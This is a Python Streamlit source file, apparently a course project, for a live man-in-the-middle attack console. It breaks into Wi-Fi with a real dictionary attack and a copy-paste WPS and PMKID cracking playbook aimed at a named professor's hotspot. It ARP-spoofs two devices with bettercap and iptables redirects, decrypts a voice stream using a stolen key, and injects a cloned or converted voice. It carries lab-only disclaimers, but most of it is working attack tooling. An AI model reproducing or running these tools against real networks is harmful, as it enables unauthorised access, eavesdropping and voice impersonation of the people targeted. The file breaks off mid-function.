#!/usr/bin/env python3
"""
live/gui_mitm.py  —  LIVE MITM attack console (passive + active, one clear flow).

The demo is split into the same steps as the runbook:

  ⓪ Network access   — scan Wi-Fi, try the password list (virtualized animation or
                       a real nmcli attempt against your own hotspot), log in.
  ① Get in the middle — scan the LAN, pick sender & receiver, choose ARP/direct,
                       then choose Passive or Active.
  ② Passive           — start intercepting and decrypt the channel you stole.
                       The receiver keeps hearing the REAL sender.
  ③ Active            — in Active mode the real voice is cut automatically when the
                         stream is intercepted. Press Start voice and speak: your mic
                         is converted into the sender's tone and streamed to the receiver.
                         A pre-made clone remains as a fallback.
  ④ Tests             — run the unit + integration tests.

Authorized lab use only, on an owned/isolated network with a consenting
participant. Lesson: encryption gives confidentiality, not authenticity.

Run:  ./run.sh mitm        (or: uv run streamlit run gui_mitm.py)
"""
import html
import os
import hashlib
import re
import socket
import subprocess
import sys
import time

_HERE = os.path.dirname(os.path.abspath(__file__))
_ROOT = os.path.dirname(_HERE)
_MITM = os.path.join(_ROOT, "mitm")
for _p in (_HERE, _ROOT, _MITM):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import streamlit as st

import crypto_core                                   # noqa: E402
import stream_proto as sp                            # noqa: E402
import wifi_crack                                    # noqa: E402  (real auto nmcli attack)
from live_engine import MitmEngine, SD_OK, SD_ERR, _own_ips    # noqa: E402
from gui_common import inject_css, level_bar, pill   # noqa: E402

# --- live wire defaults -----------------------------------------------------
LISTEN_PORT = sp.__dict__.get("LIVE_PORT", 12348)    # sender → us (and → receiver)
WORDLIST_PATH = next((p for p in (os.path.join(_ROOT, "wordlist.txt"),
                                  os.path.join(_HERE, "wordlist.txt"))
                      if os.path.exists(p)), os.path.join(_ROOT, "wordlist.txt"))
CLONE_PATH = os.path.join(_HERE, "_clone.wav")
VOICE_REF_PATH = os.path.join(_HERE, "_voice_reference.wav")
EXAMPLE_WAV = next((p for p in (os.path.join(_HERE, "samples", "example_voice.wav"),
                                os.path.join(_ROOT, "samples", "example_voice.wav"))
                    if os.path.exists(p)), os.path.join(_HERE, "samples", "example_voice.wav"))


# ---------------------------------------------------------------------------
# terminal-style helpers (match the look of the file-based console)
# ---------------------------------------------------------------------------
def inject_term_css():
    st.markdown("""
      <style>
      .term {background:#0b0f14; color:#39ff14; font-family:'DejaVu Sans Mono',
             'Courier New',monospace; padding:12px 14px; border-radius:8px;
             font-size:12.5px; line-height:1.45; white-space:pre-wrap;
             border:1px solid #1f2a36; max-height:360px; overflow:auto;}
      .term.run {border-color:#39ff14; box-shadow:0 0 8px rgba(57,255,20,.25);}
      .term .cursor {animation:blink 1s step-end infinite;}
      @keyframes blink {50%{opacity:0;}}
      .termbar {font-family:monospace; font-size:11px; color:#9fb3c8;
                background:#121821; padding:4px 10px; border-radius:6px 6px 0 0;
                border:1px solid #1f2a36; border-bottom:none;}
      .dot {height:9px;width:9px;border-radius:50%;display:inline-block;margin-right:5px;}
      .green {background:#39ff14;} .grey {background:#6b7785;}
      </style>""", unsafe_allow_html=True)


def term_block(title, text, running=False):
    dot = "green" if running else "grey"
    state = "● running" if running else "done"
    cur = "<span class='cursor'>▌</span>" if running else ""
    st.markdown(
        f"<div class='termbar'><span class='dot {dot}'></span>{html.escape(title)} "
        f"&nbsp;—&nbsp;{state}</div>"
        f"<div class='term {'run' if running else ''}'>{html.escape(text)}{cur}</div>",
        unsafe_allow_html=True)


def fmt(sec):
    return time.strftime("%H:%M:%S", time.gmtime(sec))


# ---------------------------------------------------------------------------
# network discovery helpers
# ---------------------------------------------------------------------------
def detect_my_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80)); ip = s.getsockname()[0]; s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def detect_iface():
    try:
        out = subprocess.run(["ip", "route"], capture_output=True, text=True, timeout=5).stdout
        for line in out.splitlines():
            if line.startswith("default") and " dev " in line:
                return line.split(" dev ")[1].split()[0]
    except Exception:
        pass
    return "wlo1"


def scan_networks():
    try:
        out = subprocess.run(["nmcli", "-t", "-f", "SSID,BSSID,CHAN,SIGNAL,SECURITY",
                              "dev", "wifi", "list", "--rescan", "auto"],
                             capture_output=True, text=True, timeout=25).stdout
    except Exception as exc:
        st.session_state["scan_error"] = str(exc); return []
    nets, seen = [], set()
    for line in out.splitlines():
        if not line.strip():
            continue
        parts = [p.replace("\\:", ":") for p in re.split(r"(?<!\\):", line)]
        if len(parts) < 5:
            continue
        s, b, ch, sig, sec = parts[:5]
        if (s, b) in seen:
            continue
        seen.add((s, b))
        nets.append({"ssid": s or "<hidden>", "bssid": b, "chan": ch,
                     "signal": sig, "security": sec})
    return nets


def scan_lan(timeout=3):
    """Ping-sweep this machine's /24 and read the ARP table to find other devices."""
    my = detect_my_ip()
    if my == "127.0.0.1" or my.count(".") != 3:
        return []
    base = ".".join(my.split(".")[:3])
    win = os.name == "nt"
    procs = []
    for i in range(1, 255):
        ip = f"{base}.{i}"
        if ip == my:
            continue
        cmd = (["ping", "-n", "1", "-w", "800", ip] if win
               else ["ping", "-c", "1", "-W", "1", ip])
        procs.append(subprocess.Popen(cmd, stdout=subprocess.DEVNULL,
                                      stderr=subprocess.DEVNULL))
    t0 = time.time()
    for p in procs:
        try:
            p.wait(timeout=max(0.05, timeout - (time.time() - t0)))
        except Exception:
            try:
                p.kill()
            except Exception:
                pass
    entries = []
    try:
        if win:
            out = subprocess.run(["arp", "-a"], capture_output=True, text=True, timeout=5).stdout
            for line in out.splitlines():
                m = re.match(r"\s*(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F-]{11,17})\s+", line)
                if m and m.group(1).startswith(base + "."):
                    entries.append({"ip": m.group(1),
                                    "mac": m.group(2).lower().replace("-", ":")})
        else:
            out = subprocess.run(["ip", "neigh", "show"], capture_output=True,
                                 text=True, timeout=5).stdout
            for line in out.splitlines():
                parts = line.split()
                if len(parts) >= 5 and parts[0].startswith(base + ".") and "lladdr" in parts:
                    entries.append({"ip": parts[0], "mac": parts[parts.index("lladdr") + 1]})
    except Exception:
        pass
    entries.append({"ip": my, "mac": "(this attacker machine)"})
    return sorted({e["ip"]: e for e in entries}.values(),
                  key=lambda e: tuple(int(x) for x in e["ip"].split(".")))


def ip_forward_state():
    try:
        with open("/proc/sys/net/ipv4/ip_forward") as f:
            return f.read().strip()
    except Exception:
        return "?"


def redirect_rules():
    """Best-effort: list nat PREROUTING REDIRECT rules. Reading iptables needs root,
    so try passwordless sudo first; returns (rules, could_read)."""
    for cmd in (["sudo", "-n", "iptables", "-t", "nat", "-S", "PREROUTING"],
                ["iptables", "-t", "nat", "-S", "PREROUTING"]):
        try:
            p = subprocess.run(cmd, capture_output=True, text=True, timeout=5)
            if p.returncode == 0:
                return [ln for ln in p.stdout.splitlines() if "REDIRECT" in ln], True
        except Exception:
            continue
    return [], False


def load_wordlist():
    """Passwords in EXACT file order — line N is the Nth password the attack tries.
    No reordering, no auto-appended entries: what you put on line 5 is attempt #5."""
    try:
        with open(WORDLIST_PATH, encoding="utf-8", errors="replace") as f:
            words = [ln.strip() for ln in f if ln.strip()]
        return words or ["123456", "password", "12345678", "qwerty"]
    except FileNotFoundError:
        return ["123456", "password", "12345678", "qwerty"]


# ---------------------------------------------------------------------------
# the live engine (one shared background instance)
# ---------------------------------------------------------------------------
@st.cache_resource
def get_engine():
    """One shared MITM engine for the whole session (never keyed on the mutable
    target/port, so changing the receiver never spawns a second port-holder)."""
    return MitmEngine("127.0.0.1", LISTEN_PORT, LISTEN_PORT)


# ---------------------------------------------------------------------------
# page
# ---------------------------------------------------------------------------
st.set_page_config(page_title="Live MITM Console (CS401)", page_icon="🎧", layout="wide")
inject_css()
inject_term_css()
st.title("🎧 Live MITM Attack Console — CS401")
st.caption("Authorized lab demonstration on an owned, isolated network with a "
           "consenting participant. The voice is streamed LIVE — encrypted frames "
           "play as noise until the channel is decrypted. Lesson: encryption ≠ authenticity.")

if not SD_OK:
    st.error(f"Audio engine unavailable: {SD_ERR}\n\nInstall: `pip install sounddevice` "
             "(Linux also `sudo apt install -y libportaudio2`). You can still prepare "
             "phases ⓪/① and relay/inject without local playback.")

# chosen targets / ports (filled by Phase ①, with sane defaults)
receiver_ip = st.session_state.get("recv_ip", "127.0.0.1")
listen_port = int(st.session_state.get("listen_port", LISTEN_PORT))
recv_port = int(st.session_state.get("recv_port", LISTEN_PORT))
eng = get_engine()
eng.receiver_ip = receiver_ip        # push current targets onto the shared engine
eng.receiver_port = recv_port
if not eng.running:                  # listen port only applies at bind time
    eng.listen = listen_port

# --- shared engine controls (always visible, above the tabs) ----------------
ctrl = st.columns([1.4, 1.2, 3])
if ctrl[0].button("▶ Start intercepting", type="primary",
                  use_container_width=True, key="engine_start"):
    eng.start()
if ctrl[1].button("⏹ Stop", use_container_width=True, key="engine_stop"):
    eng.stop()
with ctrl[2]:
    bits = [f"**engine:** {eng.state}"]
    if eng.mode:
        bits.append(f"mode: **{eng.mode}**")
    if eng.cut:
        bits.append("✂️ **CUT**")
    if eng.injecting:
        bits.append("🎭 **SENDING CLONE**")
    if eng.live_active:
        bits.append("🎙️ **LIVE VOICE**" + (" (loading)" if eng.live_loading else ""))
    st.markdown(" · ".join(bits))
    if eng.stolen_key:
        st.caption(f"🔑 stolen key `{eng.stolen_key[:24]}…` · relay → "
                   f"`{eng.relay_target}` {'✅' if eng.relay_ok else '…'} · "
                   f"frames seen: {eng.frames_seen}")
    if eng.detected_receiver:
        st.caption(f"Auto-detected relay target from REDIRECT: "
                   f"`{eng.detected_receiver[0]}:{eng.detected_receiver[1]}`")
    if not eng.running:
        st.caption("⚠️ Start intercepting **before** the sender connects and before running "
                   "`spoof.sh` — the redirect target must already be listening.")

# progress strip
done = lambda b: "✅" if b else "⬜"
s0 = bool(st.session_state.get("cracked_pw"))
s1 = bool(eng.receiver_ip) and not (eng.receiver_ip in _own_ips()
                                     and eng.receiver_port == eng.listen)
s2 = bool(eng.stolen_key)
s3 = eng._clone_frames is not None or eng.voice_ready
s4 = eng.injecting or eng.live_active


def receiver_hears():
    if not eng.running or not eng.stolen_key:
        return "nothing yet (waiting for a sender)"
    if eng.live_active:
        if eng.live_loading:
            return "**silence** (voice model loading)"
        if eng.live_raw:
            return "the **MITM's live mic** (raw fallback)"
        return "the **MITM's live voice** in the sender's tone"
    if eng.injecting:
        return "**your CLONED voice**"
    if eng.cut:
        return "**silence** (channel cut)"
    return "the **real sender** (passive relay)"


st.markdown(
    f"**Progress:**  {done(s0)} ⓪ Access  &nbsp; {done(s1)} ① In the middle  &nbsp; "
    f"{done(s2)} ② Key stolen  &nbsp; {done(s3)} ③ Voice ready  &nbsp; "
    f"{done(s4)} ④ Replacing"
    f"  &nbsp;&nbsp;|&nbsp;&nbsp; receiver hears: {receiver_hears()}")

tab0, tab1, tab2, tab3, tab4 = st.tabs(
    ["⓪ Network access", "① Get in the middle", "② Passive — listen & decrypt",
     "③ Active — live voice", "④ Tests"])

# ---------------------------------------------------------------------------
# PHASE 0 — ACCESS
# ---------------------------------------------------------------------------
with tab0:
    st.subheader("Phase 0 — break into the Wi-Fi network")
    st.caption("This works against any WPA/WPA2 network — including your personal "
               "phone hotspot. Put the hotspot password near the TOP of the wordlist "
               "and use the Real mode; use Virtualized mode to rehearse the animation.")

    st.markdown("### A. Scan for networks")
    if st.button("📡 Scan now", key="wifi_scan"):
        st.session_state["nets"] = scan_networks()
    nets = st.session_state.get("nets", [])
    if st.session_state.get("scan_error"):
        st.error(st.session_state["scan_error"])
    ssid = ""
    if nets:
        st.dataframe([{"SSID": n["ssid"], "Signal": n["signal"], "Chan": n["chan"],
                       "Security": n["security"], "BSSID": n["bssid"]} for n in nets],
                     use_container_width=True, hide_index=True)
        labels = [f'{n["ssid"]} (signal {n["signal"]}, {n["security"]})' for n in nets]
        ssid = nets[st.selectbox("Pick the target network", range(len(nets)),
                                 format_func=lambda i: labels[i], key="wifi_pick")]["ssid"]
    else:
        ssid = st.text_input("Target SSID (type it manually — lets the virtualized "
                             "demo run without scanning)", value="", key="manual_ssid")
        st.caption("Click Scan to list the Wi-Fi networks around you, or type the name "
                   "of your phone hotspot above.")

    st.markdown("### B. Try the password list (in order, until it connects)")
    words = load_wordlist()
    st.caption(f"Loaded **{len(words)}** passwords from `{WORDLIST_PATH}`, tried **top to "
               f"bottom** — line N is the Nth attempt. **Open that file in any text editor "
               f"and add your own guesses** (put your best guess for the professor on line 1 "
               f"so it's tried first). Save, then click below.")

    mode = st.radio("Attack mode", [
        "🟡 Virtualized — animate the list on screen (no real connection)",
        "🔴 Real — actually dial each password against the network (nmcli)"],
        index=0, key="wifi_mode",
        help="Virtualized is the demo animation and works with no network at all. "
             "Real mode is a genuine online dictionary attack: it tries every password "
             "in order and stops the instant one connects (needs Linux + nmcli).")
    real = mode.startswith("🔴")

    cset = st.columns([2, 2, 2])
    n_try = cset[0].number_input("How many to try (from line 1)", min_value=1,
                                 max_value=len(words), value=len(words), step=10,
                                 key="wifi_ntry",
                                 help="Defaults to the WHOLE list. Each real attempt takes a "
                                      "few seconds, so put likely guesses near the top. It "
                                      "runs right here and stops the moment one connects.")
    skip_short = cset[1].checkbox("Skip passwords under 8 chars (invalid Wi-Fi keys)",
                                  value=real, key="wifi_skipshort",
                                  help="WPA2 keys must be ≥8 characters, so shorter famous "
                                       "passwords can never work — skipping them saves time.")
    wait_s = cset[2].number_input("Seconds per real attempt", min_value=3, max_value=30,
                                  value=6, step=1, key="wifi_wait",
                                  disabled=not real,
                                  help="A failed nmcli join is slow. Keep this small during "
                                       "user testing; the UI waits for each attempt.")
    known = ""
    if not real:
        known = st.text_input("(Virtualized) which password is the right one?", value="",
                              key="wifi_known",
                              help="For the animation to 'find' one, type the network's real "
                                   "password; leave blank to just run through the list.")

    if st.button("🚀 Start the attack — try every password automatically",
                 type="primary", disabled=not ssid, key="wifi_bf"):
        subset = words[:int(n_try)]
        ph = st.empty(); start = time.time(); recent = []; found = None; tried = 0
        for i, pw in enumerate(subset, 1):
            if skip_short and len(pw) < 8:
                recent.append(f"  –  line {i:>3}: {pw}  (skipped, <8 chars)"); recent = recent[-12:]
                with ph.container():
                    term_block(f"dictionary attack on {ssid}",
                               f"      skipping short key on line {i}…\n\n"
                               + "\n".join(recent), running=True)
                continue
            tried += 1
            if real:
                try:
                    ok, msg = wifi_crack.try_password(ssid, pw, wait=int(wait_s))
                except Exception as exc:  # noqa: BLE001
                    st.error(f"Real mode failed at line {i}: {exc}\n\n"
                             "Real mode needs Linux + NetworkManager (`nmcli`). "
                             "Use Virtualized mode otherwise.")
                    break
            else:
                ok, msg = (known.strip() != "" and pw == known.strip()), "virtualized"
                time.sleep(0.15)
            elapsed = time.time() - start
            recent.append(f"  {'✓' if ok else '✗'}  line {i:>3}: {pw}"); recent = recent[-12:]
            lines = [f"      target SSID : {ssid}",
                     f"      mode        : {'REAL (nmcli connect)' if real else 'VIRTUALIZED'}",
                     f"      [{fmt(elapsed)}] attempt {i}/{len(subset)} "
                     f"({tried} actually dialed)", "",
                     f"      trying  ->  {pw}", "", "      recent:", *recent]
            if ok:
                lines += ["", f"      ✅ CONNECTED with: {pw}"]
            with ph.container():
                term_block(f"dictionary attack on {ssid}", "\n".join(lines), running=not ok)
            if ok:
                found = pw; break
        if found:
            st.session_state["cracked_pw"] = found
            st.session_state["cracked_ssid"] = ssid
            st.session_state["login_ok"] = real          # only 'real' mode truly joined
        else:
            st.session_state.pop("cracked_pw", None)
            st.warning(f"None of the first {len(subset)} passwords worked. Add better guesses "
                       f"to the top of `{WORDLIST_PATH}`, raise the count, or — if the password "
                       f"is long & random — it isn't dictionary-crackable (the defensive lesson).")

    if st.session_state.get("cracked_pw"):
        pw = st.session_state["cracked_pw"]
        st.success(f"🔑 PASSWORD FOUND: **{pw}**")
        if st.session_state.get("login_ok"):
            st.success(f"🌐 Really connected — attacker is now ON "
                       f"“{st.session_state.get('cracked_ssid', ssid)}”. Go to Phase ①.")
        else:
            st.info(f"(Virtualized hit.) To really join: "
                    f"`nmcli dev wifi connect \"{st.session_state.get('cracked_ssid', ssid)}\" "
                    f"password \"{pw}\"`, then go to Phase ①.")

    st.markdown("### C. The REAL attack (for the professor's hotspot)")
    st.caption("The animation above is a simulation. On the day, run these against the "
               "AP you are authorised to attack. Full detail: `WIFI_ATTACK_GUIDE.md`.")
    iface0 = st.session_state.get("iface", detect_iface())
    with st.expander("⏱️ 15-minute break-in playbook (copy-paste)"):
        st.code(
            "# prepare BEFORE the clock starts\n"
            "sudo apt install -y aircrack-ng hcxtools hcxdumptool reaver hashcat\n"
            "gunzip -k /usr/share/wordlists/rockyou.txt.gz 2>/dev/null\n"
            "printf '%s\\n' CS401 cs401 msa2024 MSA2024 Cairo2024 egypt2024 \\\n"
            "  password123 12345678 11111111 eyadmg8910 $(date +%Y) > targeted.txt\n\n"
            f"# Track A — WPS (routers; password-independent, SECONDS if vulnerable)\n"
            f"sudo airmon-ng check kill && sudo airmon-ng start {iface0}\n"
            f"sudo wash -i {iface0}\n"
            f"sudo reaver -i {iface0} -b <AP_BSSID> -c <CH> -K 1 -vv\n\n"
            f"# Track B — PMKID + GPU crack (no client needed)\n"
            f"sudo hcxdumptool -i {iface0} -o d.pcapng --enable_status=1   # ~1-2 min, Ctrl+C\n"
            "hcxpcapngtool -o h.22000 d.pcapng\n"
            "hashcat -m 22000 h.22000 targeted.txt                         # guesses first\n"
            "hashcat -m 22000 h.22000 rockyou.txt -r /usr/share/hashcat/rules/best64.rule\n\n"
            f"# restore afterwards\n"
            f"sudo airmon-ng stop {iface0} && sudo systemctl restart NetworkManager",
            language="bash")
        st.markdown("- **Router with WPS →** Pixie-Dust (`reaver -K`): fastest, any password.\n"
                    "- **Otherwise →** PMKID + `hashcat rockyou + best64`, **targeted.txt tried first**.\n"
                    "- Grow `targeted.txt` with anything you know about the professor (name, "
                    "course `CS401`, room, year).")

# ---------------------------------------------------------------------------
# PHASE 1 — GET IN THE MIDDLE (spoofing + mode choice)
# ---------------------------------------------------------------------------
with tab1:
    st.subheader("Phase 1 — get between the sender and the receiver")
    my_ip = detect_my_ip()

    method = st.radio(
        "Interception method",
        ["🕵️ ARP spoofing (stealthy — needs a Wi-Fi without client isolation)",
         "🎯 Direct (reliable — works on any Wi-Fi, no ARP needed)"],
        key="live_method",
        help="ARP spoofing silently redirects traffic, but many routers / all phone "
             "hotspots block client-to-client traffic. Direct mode always works: the "
             "sender simply points at this attacker.")

    st.markdown("### A. Discover the two victims (scan the LAN)")
    iface = st.text_input("Your Wi-Fi interface", value=st.session_state.get("iface", detect_iface()),
                          key="live_iface")
    st.session_state["iface"] = iface
    if st.button("🔎 Scan the network for devices", key="live_lanscan"):
        with st.spinner("ping-sweeping the subnet…"):
            st.session_state["lan"] = scan_lan()
    lan = st.session_state.get("lan", [])
    sender_ip = chosen_recv = ""
    manual_targets = bool(st.session_state.get("manual_targets"))
    if lan and not manual_targets:
        st.dataframe([{"IP": e["ip"], "MAC": e["mac"]} for e in lan],
                     use_container_width=True, hide_index=True)
        ips = [e["ip"] for e in lan]
        victims = [ip for ip in ips if ip != my_ip] or ips
        c = st.columns(2)
        if st.session_state.get("live_pick_sender") not in victims:
            st.session_state.pop("live_pick_sender", None)
        sender_ip = c[0].selectbox("Which device is the SENDER?", victims,
                                   key="live_pick_sender")
        recv_opts = [ip for ip in ips if ip not in (my_ip, sender_ip)] or ips
        if st.session_state.get("live_pick_recv") not in recv_opts:
            st.session_state.pop("live_pick_recv", None)
        chosen_recv = c[1].selectbox("Which device is the RECEIVER?", recv_opts,
                                     key="live_pick_recv")
        st.caption(f"This laptop (`{my_ip}`) is the MITM and is left out of both lists.")
        st.session_state["sender_ip"] = sender_ip
        st.session_state["recv_ip"] = chosen_recv
        if sender_ip == chosen_recv:
            st.error("Pick two DIFFERENT devices — the MITM must sit between them.")
        elif chosen_recv == my_ip:
            st.error("That is this MITM laptop — pick the real receiver.")
        else:
            eng.receiver_ip = chosen_recv
    elif manual_targets:
        st.caption("Manual target addresses are active. Change or clear them below.")
    else:
        st.caption("Click Scan (after all three laptops are on the Wi-Fi and have pinged "
                   "each other once) to list devices and pick the sender & receiver.")

    with st.expander("Manual addresses — use if the scan misses a device",
                     expanded=not lan):
        mc = st.columns(2)
        manual_sender = mc[0].text_input(
            "Sender IP (used by ARP/spoof.sh)",
            value=st.session_state.get("sender_ip", ""), key="manual_sender_ip")
        manual_recv = mc[1].text_input(
            "Receiver IP (relay target)",
            value=st.session_state.get("recv_ip", ""), key="manual_recv_ip")
        mb = st.columns(2)
        if mb[0].button("Use these addresses", key="manual_apply"):
            if not manual_recv.strip():
                st.error("The receiver IP is required.")
            else:
                st.session_state["sender_ip"] = manual_sender.strip()
                st.session_state["recv_ip"] = manual_recv.strip()
                st.session_state["manual_targets"] = True
                eng.receiver_ip = manual_recv.strip()
                st.rerun()
        if mb[1].button("Use the scan selection instead", key="manual_clear",
                        disabled=not lan):
            st.session_state["manual_targets"] = False
            st.rerun()

    sip = st.session_state.get("sender_ip") or "<sender-ip>"
    rip = st.session_state.get("recv_ip") or "<receiver-ip>"

    st.markdown("### B. Ports")
    colp = st.columns(2)
    lp = colp[0].number_input("Listen port (sender → us)", min_value=1024, max_value=65535,
                              value=listen_port, step=1, key="live_lp")
    rp = colp[1].number_input("Receiver port (us → receiver)", min_value=1024, max_value=65535,
                              value=recv_port, step=1, key="live_rp")
    st.session_state["listen_port"] = int(lp)
    st.session_state["recv_port"] = int(rp)
    eng.receiver_port = int(rp)
    if not eng.running:
        eng.listen = int(lp)      # only applies at bind time
    else:
        st.caption("Port changes apply the next time you press **⏹ Stop → ▶ Start**.")

    st.markdown("### C. Choose the mode")
    amode = st.radio(
        "Mode",
        ["🟢 Passive — listen only (the receiver still hears the REAL sender)",
         "😈 Active — CUT the channel and speak to the receiver in the sender's voice"],
        index=0 if eng.mode == "passive" else 1,
        key="phase1_attack_mode", label_visibility="collapsed")
    mode = "active" if amode.startswith("😈") else "passive"
    st.session_state["attack_mode"] = mode
    eng.set_mode(mode)

    if mode == "passive":
        st.success("**Passive selected.** Go to **② Passive — listen & decrypt**: "
                   "the real stream is relayed to the receiver and you can eavesdrop on it "
                   "with the stolen key.")
    else:
        st.warning("**Active selected.** Press **▶ Start intercepting** now. As soon as the "
                   "sender connects, the real voice is **CUT automatically** — the receiver "
                   "hears silence. Then go to **③ Active — live voice** and press "
                   "**Start voice** to speak in the sender's tone.")

    if eng.running and eng.relay_ok:
        if st.button("Apply this mode to the current call", key="apply_mode_now"):
            if mode == "active":
                eng.cut_channel()
            else:
                eng.restore_channel()
            st.rerun()
        st.caption("Mode changes after a stream is already open need this button "
                   "(or Stop → Start).")

    st.divider()

    if method.startswith("🎯"):
        st.success(f"**Direct intercept — this attacker is at `{my_ip}`.**")
        st.markdown(
            f"1. On the **receiver**: press **▶ Start listening** first.\n"
            f"2. On the **MITM (here)**: pick the real **receiver** above so we forward to it "
            f"(`{rip}:{int(rp)}`), then press **▶ Start intercepting** (top of the page).\n"
            f"3. On the **sender**: set **Receiver IP = `{my_ip}`** (this attacker) and "
            f"**port = {int(lp)}**, then start speaking.\n\n"
            f"No ARP, no `iptables`, no `sudo` — the attacker is literally in the path. "
            f"Use this if ARP spoofing captured nothing (phone hotspots usually isolate clients).")
    else:
        st.markdown(
            "ARP spoofing lies to both victims — *“I am the receiver”* to the sender and "
            "vice-versa — so their packets detour through this laptop, where `iptables` "
            "redirects them into our live listener.")
        st.warning("⏱️ **ORDER MATTERS — listener → redirect → fresh sender connection.**  \n"
                   "1. Press **▶ Start intercepting** at the top **first**. The REDIRECT below "
                   "sends the sender's connection to this laptop's listen port; if nothing is "
                   "listening there, the sender is reset (the classic *WinError 10054*) and the "
                   "MITM sees nothing.  \n"
                   "2. Run §D (or `spoof.sh`).  \n"
                   "3. **⏹ Stop → ▶ Start** on the sender so a **fresh** connection hits the "
                   "REDIRECT — an already-open stream bypasses the rule. The receiver must also "
                   "be in **▶ Start listening**.")
        st.markdown("### D. Position yourself — run these on the MITM laptop (as root)")
        st.success(f"**One-command option (terminal) — with the listener already up:** does all "
                   f"of §D + bettercap and auto-restores on Ctrl+C —\n\n"
                   f"```bash\ncd live\nsudo ./spoof.sh {iface} {sip} {rip} {int(rp)} {int(lp)}\n```\n"
                   f"Keep the MITM app open (it is already listening). It refuses to start if "
                   f"port {int(lp)} has no listener.")
        st.caption("…or run the individual commands below if you prefer:")
        st.code(f"sudo sysctl -w net.ipv4.ip_forward=1\n"
                f"sudo iptables -I FORWARD -i {iface} -o {iface} -j ACCEPT\n"
                f"# divert the voice stream into THIS app (no -s: matches the sender"
                f" whatever its IP):\n"
                f"sudo iptables -t nat -A PREROUTING -i {iface} "
                f"-p tcp --dport {int(rp)} -j REDIRECT --to-port {int(lp)}\n"
                f"# clear any flow that opened BEFORE the rule, so it re-hits the rule:\n"
                f"sudo apt install -y conntrack 2>/dev/null; sudo conntrack -F\n"
                f"# start the spoof (keep this window open):\n"
                f"sudo bettercap -iface {iface} -eval "
                f"\"set arp.spoof.internal true; set arp.spoof.targets {sip},{rip}; "
                f"set arp.spoof.fullduplex true; arp.spoof on\"",
                language="bash")
        st.markdown(
            f"- **`iptables -t nat -A PREROUTING … REDIRECT --to-port {int(lp)}`** — diverts "
            f"the sender's connection up into this program instead of letting the kernel "
            f"forward it on. Only applies to connections that **open after** it exists.\n"
            f"- **`conntrack -F`** — wipes the tracked state of any stream that was already "
            f"open, forcing it to be re-evaluated (so you don't have to reboot the sender's "
            f"Wi-Fi). Pair it with a **Stop→Start on the sender** for a clean new connection.\n"
            f"- **`-I FORWARD -i {iface} -o {iface} -j ACCEPT`** — if **Docker** is installed "
            f"it sets FORWARD to **DROP**, black-holing the victims (their Wi-Fi drops).\n"
            f"- **`arp.spoof.internal true`** — poisons traffic **between the two LAN "
            f"devices**, not just the gateway; without it the voice stream never reaches you.")
        st.caption("On the sender set **Receiver IP = the receiver's REAL IP** "
                   f"(`{rip}`), not this attacker — ARP spoofing does the redirect invisibly.")

        st.markdown("### E. ✅ Verify — read your `tcpdump` correctly")
        st.code(f"sudo tcpdump -i {iface} -n tcp port {int(rp)}", language="bash")
        st.markdown(
            f"- **No packets at all** → ARP spoof isn't diverting traffic (Wi-Fi client "
            f"isolation / phone hotspot). Switch Phase ① to **🎯 Direct**.\n"
            f"- **Packets from the sender, AND the receiver `{rip}.{int(rp)} > sender` ACKing "
            f"them** → the connection is going **end-to-end** (not intercepted). It opened "
            f"before the rule — run `conntrack -F` and **Stop→Start the sender**.\n"
            f"- **Packets from the sender but the receiver is NOT ACKing** → REDIRECT grabbed "
            f"it; this app is now the endpoint. Check the key in the status bar above. Confirm hits:\n"
            f"  ```\n  sudo iptables -t nat -L PREROUTING -n -v   # REDIRECT line pkts > 0\n  ```")

        st.markdown("#### 🧹 Stop the attack & restore the network (run when done)")
        st.code(f"# Ctrl+C the bettercap window first, then:\n"
                f"sudo iptables -D FORWARD -i {iface} -o {iface} -j ACCEPT\n"
                f"sudo iptables -t nat -D PREROUTING -i {iface} "
                f"-p tcp --dport {int(rp)} -j REDIRECT --to-port {int(lp)}\n"
                f"sudo sysctl -w net.ipv4.ip_forward=0\n"
                f"sudo systemctl restart NetworkManager",
                language="bash")

    if (not st.session_state.get("recv_ip") or not eng.receiver_ip
            or (eng.receiver_ip in _own_ips()
                and eng.receiver_port == eng.listen)):
        st.warning("⚠️ Pick the real **RECEIVER** above before you start intercepting, so "
                   "we know where to relay the voice. If the target is this MITM's own "
                   "listener, the relay would loop forever.")

# ---------------------------------------------------------------------------
# PHASE 2 — PASSIVE: decrypt & listen
# ---------------------------------------------------------------------------
with tab2:
    st.subheader("Phase 2 — Passive: hear exactly what the sender is saying")
    st.markdown(
        "After the sender's stream reaches us (Phase ①), press **▶ Start intercepting** at "
        "the top. The receiver keeps getting the **real voice**, and here you hear **noise** "
        "until you press **🔓 Decrypt** — then the same live stream turns into clear speech. "
        "The key was handed to us in the clear in the handshake.")

    st.markdown(
        f"**What the receiver hears right now:** {receiver_hears()}")

    if eng.live_active:
        st.warning("🎙️ Your live voice is being converted and sent to the receiver "
                   "(Phase ③). Stop it there to return to silence.")
    elif eng.injecting:
        st.warning("🎭 The pre-made clone is being sent to the receiver (Phase ③). You are "
                   "still hearing the sender's real voice here, locally.")
    elif eng.cut:
        st.warning("✂️ The channel is currently CUT (Phase ③). The receiver hears silence. "
                   "Start live voice, or restore the real sender in Phase ③.")

    cc = st.columns([2, 2])
    if cc[0].button(("🔓 Decrypt: clear voice" if not eng.decrypt else "🔒 Encrypt: noise"),
                    type="primary", use_container_width=True, key="live_eaves"):
        eng.decrypt = not eng.decrypt
        st.rerun()
    cc[1].caption("Toggle this to show the difference: ciphertext = noise, decrypted = voice. "
                  "This only affects YOUR speaker; the receiver is unaffected.")

    @st.fragment(run_every=0.25)
    def passive_view():
        e = get_engine()
        if e.live_active:
            if e.live_loading:
                pill("🎙️ LIVE VOICE — loading the conversion model (receiver hears silence)",
                     "#ffcc33", "#0b0f14")
            elif e.live_raw:
                pill("🎙️ LIVE VOICE — RAW mic fallback (model unavailable)", "#ffcc33", "#0b0f14")
            else:
                pill("🎙️ LIVE VOICE — receiver hears your converted voice", "#ff5a5a", "#ffffff")
        elif e.injecting:
            pill("🎭 ACTIVE — the receiver is hearing your clone (local eavesdrop below)", "#ff5a5a", "#ffffff")
        elif e.cut:
            pill("✂️ CHANNEL CUT — the receiver hears silence", "#ffcc33", "#0b0f14")
        elif e.running and e.stolen_key:
            pill("🕵️ INTERCEPTING — real voice relayed to the receiver", "#39ff14")
        elif e.running:
            pill(f"… {e.state}", "#ffcc33")
        else:
